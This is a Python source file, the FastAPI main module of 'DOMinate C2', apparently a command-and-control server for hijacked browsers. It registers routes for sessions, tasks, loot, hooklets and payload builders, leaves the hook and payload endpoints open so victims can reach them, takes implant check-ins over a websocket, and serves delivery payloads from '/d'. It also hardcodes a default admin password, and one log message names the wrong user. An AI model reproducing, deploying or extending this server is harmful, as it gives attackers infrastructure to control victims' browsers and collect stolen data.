"""
DOMinate - C2 Server
Main FastAPI application entry point.
"""

from __future__ import annotations

import asyncio
import logging
from contextlib import asynccontextmanager
from pathlib import Path

from fastapi import FastAPI, WebSocket, Request
from fastapi.middleware.cors import CORSMiddleware
from fastapi.staticfiles import StaticFiles
from fastapi.responses import JSONResponse
from starlette.types import ASGIApp, Receive, Scope, Send
from sqlalchemy import select

import uvicorn

from server.config import get_settings, get_c2_url
from server.models import init_db, AsyncSessionLocal
from server.models.user import User
from server.core.ws_handler import ws_handler
from server.core.session_manager import SessionManager
from server.core.auth import decode_token, hash_password
from server.api.sessions import router as sessions_router
from server.api.tasks import router as tasks_router
from server.api.modules import router as modules_router
from server.api.loot import router as loot_router
from server.api.auth import router as auth_router
from server.api.hooklets import router as hooklets_router
from server.api.builders import router as builders_router
from server.api.collect import router as collect_router
from server.api.hook_comms import router as hook_comms_router

logger = logging.getLogger("dominate.server")

settings = get_settings()


# ---------------------------------------------------------------------------
# Auth middleware (JWT-based)
# ---------------------------------------------------------------------------

_PUBLIC_PATHS_EXACT = frozenset({
    "/api/v1/auth/login",
    "/api/v1/auth/logout",
})
_PUBLIC_PATH_PREFIXES = (
    "/api/hook/",
    "/sse/",
)


class AuthMiddleware:
    """JWT bearer-token authentication for API routes (pure ASGI)."""

    def __init__(self, app: ASGIApp) -> None:
        self.app = app

    async def __call__(self, scope: Scope, receive: Receive, send: Send) -> None:
        if scope["type"] != "http":
            await self.app(scope, receive, send)
            return

        request = Request(scope)
        path = request.url.path

        if not path.startswith("/api"):
            await self.app(scope, receive, send)
            return

        if path in _PUBLIC_PATHS_EXACT or any(
            path.startswith(p) for p in _PUBLIC_PATH_PREFIXES
        ):
            await self.app(scope, receive, send)
            return

        if path.startswith("/api/v1/hooklets/") and path.endswith("/payload"):
            await self.app(scope, receive, send)
            return

        token = None
        auth_header = request.headers.get("Authorization")
        if auth_header and auth_header.startswith("Bearer "):
            token = auth_header[7:]
        else:
            token = request.cookies.get("dominate_token")

        if not token:
            response = JSONResponse(
                status_code=401,
                content={"detail": "Missing authentication token"},
            )
            await response(scope, receive, send)
            return

        payload = decode_token(token)
        if not payload:
            response = JSONResponse(
                status_code=401,
                content={"detail": "Invalid or expired token"},
            )
            await response(scope, receive, send)
            return

        await self.app(scope, receive, send)


# ---------------------------------------------------------------------------
# Seed default user
# ---------------------------------------------------------------------------

async def _seed_default_user() -> None:
    async with AsyncSessionLocal() as db:
        result = await db.execute(select(User).where(User.username == "admin"))
        if result.scalar_one_or_none() is None:
            user = User(
                username="admin",
                password_hash=hash_password("mudar@123"),
                must_change_password=True,
            )
            db.add(user)
            await db.commit()
            logger.info("Default user 'java' created (password must be changed on first login)")


# ---------------------------------------------------------------------------
# Background cleanup task
# ---------------------------------------------------------------------------

_cleanup_task: asyncio.Task | None = None


async def _stale_session_cleanup_loop() -> None:
    sm = SessionManager()
    while True:
        try:
            await asyncio.sleep(settings.CLEANUP_INTERVAL)
            async with AsyncSessionLocal() as db:
                count = await sm.cleanup_stale(db, settings.STALE_SESSION_TIMEOUT)
                if count:
                    logger.info("Cleaned up %d stale sessions", count)
        except asyncio.CancelledError:
            break
        except Exception:
            logger.exception("Error in stale session cleanup")


# ---------------------------------------------------------------------------
# Lifespan
# ---------------------------------------------------------------------------

@asynccontextmanager
async def lifespan(app: FastAPI):
    global _cleanup_task

    logging.basicConfig(
        level=logging.INFO,
        format="%(asctime)s [%(levelname)s] %(name)s: %(message)s",
    )
    logger.info("Initializing database...")
    await init_db()
    await _seed_default_user()
    logger.info("Database ready.")

    _cleanup_task = asyncio.create_task(_stale_session_cleanup_loop())
    logger.info(
        "DOMinate C2 server starting on %s:%s (cleanup every %ds)",
        settings.HOST,
        settings.PORT,
        settings.CLEANUP_INTERVAL,
    )

    yield

    if _cleanup_task is not None:
        _cleanup_task.cancel()
        try:
            await _cleanup_task
        except asyncio.CancelledError:
            pass
    logger.info("DOMinate C2 server shut down.")


# ---------------------------------------------------------------------------
# Application
# ---------------------------------------------------------------------------

app = FastAPI(
    title="DOMinate C2",
    version="1.0.0",
    lifespan=lifespan,
    docs_url=None,
    redoc_url=None,
    openapi_url=None,
)

app.add_middleware(
    CORSMiddleware,
    allow_origins=settings.ALLOWED_ORIGINS,
    allow_credentials=True,
    allow_methods=["*"],
    allow_headers=["*"],
)

app.add_middleware(AuthMiddleware)

# API routers
app.include_router(auth_router, prefix="/api/v1")
app.include_router(sessions_router, prefix="/api/v1", tags=["sessions"])
app.include_router(tasks_router, prefix="/api/v1", tags=["tasks"])
app.include_router(modules_router, prefix="/api/v1", tags=["modules"])
app.include_router(loot_router, prefix="/api/v1", tags=["loot"])
app.include_router(hooklets_router, prefix="/api/v1", tags=["hooklets"])
app.include_router(builders_router, prefix="/api/v1", tags=["builders"])
app.include_router(collect_router)
app.include_router(hook_comms_router)


@app.websocket(settings.WS_PATH)
async def websocket_endpoint(ws: WebSocket):
    await ws.accept()

    try:
        first_msg = await asyncio.wait_for(ws.receive_json(), timeout=5.0)
    except (asyncio.TimeoutError, Exception):
        # No message received — fall back to cookie auth for panel
        cookie_token = ws.cookies.get("dominate_token")
        if cookie_token and decode_token(cookie_token):
            await _handle_panel_ws_accepted(ws)
            return
        await ws.close(code=4001, reason="Auth timeout")
        return

    if isinstance(first_msg, dict) and first_msg.get("type") == "checkin":
        await ws_handler.handle_connection_from_checkin(ws, first_msg)
    elif isinstance(first_msg, dict) and first_msg.get("type") == "auth":
        token = first_msg.get("token", "")
        if token and decode_token(token):
            await _handle_panel_ws_accepted(ws)
        elif ws.cookies.get("dominate_token") and decode_token(ws.cookies.get("dominate_token")):
            await _handle_panel_ws_accepted(ws)
        else:
            await ws.close(code=4003, reason="Invalid token")
    else:
        await ws.close(code=4001, reason="Unexpected first message")


async def _handle_panel_ws_accepted(ws: WebSocket):
    """Panel realtime WebSocket loop — receives event broadcasts."""
    panel_id = f"panel-{id(ws)}"
    ws_handler.panel_connections[panel_id] = ws
    try:
        while True:
            await ws.receive()
    except Exception:
        pass
    finally:
        ws_handler.panel_connections.pop(panel_id, None)


@app.get("/health")
async def health():
    return {"name": "DOMinate C2", "version": "1.0.0", "status": "operational"}


@app.get("/")
@app.get("/login")
async def root():
    from starlette.responses import RedirectResponse
    return RedirectResponse(url="/panel/", status_code=302)


@app.get("/favicon.ico")
@app.get("/favicon.png")
@app.get("/apple-touch-icon.png")
@app.get("/apple-touch-icon-precomposed.png")
async def serve_icon():
    icon = Path(__file__).resolve().parent.parent / "panel" / "public" / "favicon.png"
    if icon.exists():
        from starlette.responses import FileResponse
        return FileResponse(icon, media_type="image/png")
    return JSONResponse(status_code=404, content={"detail": "Not found"})


@app.get("/api/v1/config/c2-url")
async def get_c2_url_endpoint(request: Request):
    """Return the C2 server's external URL (public, no auth required)."""
    return {"url": get_c2_url()}


_delivery_dist = Path(__file__).resolve().parent.parent / "delivery" / "dist"
_delivery_dist.mkdir(parents=True, exist_ok=True)
app.mount(
    "/d",
    StaticFiles(directory=str(_delivery_dist), html=True),
    name="delivery",
)

_panel_dist = Path(__file__).resolve().parent.parent / "panel" / "dist"
if _panel_dist.is_dir():
    app.mount(
        "/panel",
        StaticFiles(directory=str(_panel_dist), html=True),
        name="panel",
    )


if __name__ == "__main__":
    uvicorn.run(
        "server.main:app",
        host=settings.HOST,
        port=settings.PORT,
        reload=True,
        log_level="info",
    )
